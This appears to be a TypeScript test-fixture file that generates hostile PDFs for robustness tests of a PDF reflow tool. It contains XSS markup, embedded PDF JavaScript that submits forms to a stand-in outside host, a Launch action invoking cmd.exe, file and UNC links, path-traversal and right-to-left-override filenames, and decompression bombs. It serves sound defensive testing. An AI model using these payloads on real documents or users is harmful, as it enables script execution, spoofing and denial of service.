import { deflateSync } from 'node:zlib';
import { writePdf } from './reflow-pdf';

/** Sets a mark when it runs anywhere, and asks for an address that nobody may ask for. */
export const markup = '<img src=x onerror="window.__ran=1"><script>window.__ran=1</script><a href="javascript:window.__ran=1">x</a>';
export const outsideHost = 'outside.invalid';

const escaped = (text: string) => text.replace(/[\\()]/g, '\\$&');
/** A PDF text string in UTF-16, for signs that Latin-1 lacks. */
const wide = (text: string) => `<FEFF${[...Buffer.from(text, 'utf16le').swap16()].map((byte) => byte.toString(16).padStart(2, '0')).join('')}>`;
const stream = (body: string, entries = '') => `<< ${entries}/Length ${body.length} >>\nstream\n${body}\nendstream`;
const packed = (body: Buffer, entries = '') => stream(deflateSync(body, { level: 9 }).toString('latin1'), `/Filter /FlateDecode ${entries}`);
const line = (text: string, y: number, size = 12) => `BT /F1 ${size} Tf 60 ${y} Td (${escaped(text)}) Tj ET`;
const prose = (words: string) => [line(words, 720, 18), ...Array.from({ length: 12 }, (_, index) => line(`${words}. The ferry left before the lamps were out, line ${index + 1}.`, 680 - index * 16))].join('\n');
const font = '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>';

type Simple = { catalog?: string; page?: string; content?: string; more?: string[]; trailerInfo?: string; box?: string };

/** One page. Its own objects start at 7. */
function onePage({ catalog = '', page = '', content = prose('A quiet page'), more = [], box = '0 0 612 792' }: Simple = {}) {
  return writePdf([
    `<< /Type /Catalog /Pages 2 0 R ${catalog} >>`,
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    `<< /Type /Page /Parent 2 0 R /MediaBox [${box}] /Resources << /Font << /F1 5 0 R >> /XObject << /X 7 0 R >> >> /Contents 4 0 R ${page} >>`,
    stream(content),
    font,
    '<< >>',
    ...(more.length > 0 ? more : ['<< >>']),
  ]);
}

/** Every way in which a PDF can ask for a script, a program, another file or an address. */
export function activePdf() {
  const script = escaped(`window.__ran = 1; this.submitForm("https://${outsideHost}/js"); app.launchURL("https://${outsideHost}/launch"); app.alert("ran")`);
  const run = `<< /S /JavaScript /JS (${script}) >>`;
  const actions = [
    run,
    '<< /S /Launch /F (calc.exe) /Win << /F (cmd.exe) /P (/c calc) >> >>',
    '<< /S /URI /URI (javascript:window.__ran=1) >>',
    '<< /S /URI /URI (data:text/html,<script>opener.__ran=1</script>) >>',
    '<< /S /URI /URI (file:///C:/Windows/win.ini) >>',
    `<< /S /URI /URI (https://${outsideHost}/visit) >>`,
    `<< /S /GoToR /F (\\\\\\\\${outsideHost}\\\\share\\\\a.pdf) /D [0 /Fit] >>`,
    `<< /S /SubmitForm /F << /FS /URL /F (https://${outsideHost}/form) >> >>`,
    `<< /S /ImportData /F (https://${outsideHost}/data.fdf) >>`,
    '<< /S /GoToE /T << /R /C /N (inside.html) >> >>',
  ];
  const links = actions.map((action, index) => (
    `<< /Type /Annot /Subtype /Link /Rect [60 ${60 + index * 20} 300 ${76 + index * 20}] /Border [0 0 0] /A ${action} >>`
  ));
  const field = (type: string, value: string, index: number, extra = '') => (
    `<< /Type /Annot /Subtype /Widget /FT /${type} /T (${escaped(markup)}${index}) /V (${escaped(value)}) /DA (/F1 10 Tf 0 g) /Rect [320 ${100 + index * 30} 560 ${120 + index * 30}] /F 4 /AA << /K ${run} /F ${run} /C ${run} >> ${extra}>>`
  );
  return onePage({
    catalog: [
      `/OpenAction ${run}`, `/AA << /WC ${run} /DC ${run} >>`,
      `/Names << /JavaScript << /Names [(a) ${run}] >> /EmbeddedFiles << /Names [(inside.html) 9 0 R] >> >>`,
      `/AcroForm << /Fields [] /NeedAppearances true /DR << /Font << /F1 5 0 R >> >> /DA (/F1 10 Tf 0 g) /XFA 10 0 R >>`,
      '/Outlines 11 0 R',
    ].join(' '),
    page: [
      `/AA << /O ${run} /C ${run} >>`,
      `/Annots [${links.join(' ')} ${field('Tx', markup, 0)} ${field('Ch', markup, 1, `/Opt [(${escaped(markup)})] `)} ${field('Btn', 'Off', 2, `/A ${run} `)}`
        + ` << /Type /Annot /Subtype /FileAttachment /Rect [60 300 80 320] /FS 9 0 R /Contents (${escaped(markup)}) >>`
        + ` << /Type /Annot /Subtype /Text /Rect [90 300 110 320] /T (${escaped(markup)}) /Contents (${escaped(markup)}) >>`
        + ` << /Type /Annot /Subtype /RichMedia /Rect [120 300 140 320] >>`
        + ` << /Type /Annot /Subtype /FreeText /Rect [150 300 300 320] /DA (/F1 10 Tf) /RC (${escaped(`<body>${markup}</body>`)}) /Contents (${escaped(markup)}) >>]`,
    ].join(' '),
    content: [prose('Active contents'), line(markup, 440, 6)].join('\n'),
    more: [
      '<< >>',
      stream(markup, '/Type /EmbeddedFile /Subtype /text#2Fhtml '),
      '<< /Type /Filespec /F (..\\\\..\\\\inside.html) /UF (../../inside.html) /EF << /F 8 0 R >> >>',
      stream(`<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/"><script>window.__ran=1</script></xdp:xdp>`),
      '<< /Type /Outlines /First 12 0 R /Last 12 0 R /Count 1 >>',
      `<< /Title (${escaped(`Chapter ${markup}`)}) /Parent 11 0 R /A ${run} >>`,
    ],
  });
}

/** What the file says about itself, as markup and with signs that turn the direction of text. */
export function hostileWords() {
  const chapters = [`Chapter one ${markup}`, 'Chapter two \u202egnp.exe\u202c \u2066x', `Chapter ${'three '.repeat(4000)}`];
  const pdf = writePdf([
    '<< /Type /Catalog /Pages 2 0 R /Outlines 6 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 5 0 R >> >> /Contents 4 0 R >>',
    stream([line(markup, 740, 8), prose('Words of a stranger')].join('\n')),
    font,
    '<< /Type /Outlines /First 7 0 R /Last 9 0 R /Count 3 >>',
    ...chapters.map((title, index) => `<< /Title ${wide(title)} /Parent 6 0 R /Dest [3 0 R /XYZ 0 ${700 - index * 60} null]${index > 0 ? ` /Prev ${6 + index} 0 R` : ''}${index < 2 ? ` /Next ${8 + index} 0 R` : ''} >>`),
    `<< /Title ${wide(`The \u202eevil\u202c tale ${markup}`)} /Author ${wide(`Nobody \u202e${markup}`)} >>`,
  ]).toString('latin1');
  return Buffer.from(pdf.replace('/Root 1 0 R', '/Root 1 0 R /Info 10 0 R'), 'latin1');
}

const repeated = (text: string, count: number) => text.repeat(count);
export const nestedPdf = (depth: number) => onePage({ content: `${repeated('q ', depth)}${prose('Below many states')}` });
/** The same with a picture that has to be searched for print. */
export const nestedPicturePdf = (depth: number, words = true) => onePage({
  content: `${repeated('q ', depth)}${words ? prose('Below many states') : ''}\nq 400 0 0 400 100 60 cm /X Do Q`,
  more: [packed(Buffer.from(Array.from({ length: 400 * 400 }, (_, index) => (Math.floor(index / 400) % 16 < 5 && index % 7 < 4 ? 20 : 240))), '/Type /XObject /Subtype /Image /Width 400 /Height 400 /ColorSpace /DeviceGray /BitsPerComponent 8 ')],
});

/** Files whose structure is meant to make a reader loop, grow without end or fall over. Each has to end in a book or in a clear refusal. */
export const strangeFiles: Record<string, () => Buffer> = {
  'huge-page': () => onePage({ box: '0 0 100000000 100000000' }),
  'thin-page': () => onePage({ box: '0 0 14400 0.01' }),
  'empty-page': () => onePage({ box: '0 0 0 0' }),
  'odd-numbers': () => onePage({ box: '-1e999 NaN 99999999999999999999 -5', page: '/Rotate 37 /UserUnit 100000' }),
  'false-count': () => Buffer.from(onePage().toString('latin1').replace('/Count 1 >>', '/Count 2147483647 >>'), 'latin1'),
  'negative-count': () => Buffer.from(onePage().toString('latin1').replace('/Count 1 >>', '/Count -7 >>'), 'latin1'),
  'page-tree-loop': () => writePdf([
    '<< /Type /Catalog /Pages 2 0 R >>', '<< /Type /Pages /Kids [3 0 R] /Count 5 >>', '<< /Type /Pages /Parent 2 0 R /Kids [2 0 R] /Count 5 >>',
  ]),
  'deep-page-tree': () => {
    const depth = 3000;
    return writePdf([
      '<< /Type /Catalog /Pages 2 0 R >>',
      ...Array.from({ length: depth }, (_, index) => `<< /Type /Pages /Kids [${index + 3} 0 R] /Count 1 >>`),
      `<< /Type /Page /Parent ${depth + 1} 0 R /MediaBox [0 0 612 792] >>`,
    ]);
  },
  'deep-arrays': () => onePage({ page: `/Strange ${repeated('[', 50_000)}${repeated(']', 50_000)}` }),
  'deep-content': () => nestedPdf(200_000),
  'form-loop': () => onePage({
    content: '/X Do',
    more: [stream('/X Do /X Do', '/Type /XObject /Subtype /Form /BBox [0 0 612 792] /Resources << /XObject << /X 7 0 R >> >> ')],
  }),
  'outline-loop': () => onePage({
    catalog: '/Outlines 7 0 R',
    more: ['<< /Type /Outlines /First 8 0 R /Last 8 0 R >>', '<< /Title (Again) /Parent 7 0 R /First 8 0 R /Next 8 0 R /Dest [3 0 R /Fit] >>'],
  }),
  // 64 MB of spaces in 63 KB.
  'packed-content': () => {
    const file = onePage({ more: [packed(Buffer.alloc(64 * 1024 * 1024, 32))] }).toString('latin1');
    return Buffer.from(file.replace('/Contents 4 0 R', '/Contents 7 0 R'), 'latin1');
  },
  // 900 million pixels in 110 KB.
  'packed-picture': () => onePage({
    content: `${prose('Beside a large picture')}\nq 400 0 0 400 60 60 cm /X Do Q`,
    more: [packed(Buffer.alloc((30_000 / 8) * 30_000), '/Type /XObject /Subtype /Image /Width 30000 /Height 30000 /ColorSpace /DeviceGray /BitsPerComponent 1 ')],
  }),
  'cut-in-half': () => { const file = activePdf(); return file.subarray(0, Math.floor(file.length / 2)); },
  'false-table': () => Buffer.from(onePage().toString('latin1').replace(/\d{10} 00000 n/g, '0000000001 00000 n'), 'latin1'),
  'no-end': () => Buffer.from(onePage().toString('latin1').replace(/startxref[\s\S]*$/, ''), 'latin1'),
  'only-a-header': () => Buffer.from('%PDF-1.7\n'),
  noise: () => Buffer.concat([Buffer.from('%PDF-1.7\n'), Buffer.from(Array.from({ length: 200_000 }, (_, index) => (index * 7919 + (index >> 3) * 31) & 255))]),
};

/** Names that mislead, break a line, look like a path or are markup. */
export const hostileNames = [
  'invoice\u202efdp.exe.pdf', 'two\nlines\u0000\u0007.pdf', '..\\..\\..\\windows\\up.pdf', `${markup}.pdf`, `${'long '.repeat(80)}.pdf`, '\u202e\u2066.pdf',
];

export const plainPdf = (words: string) => onePage({ content: prose(words) });
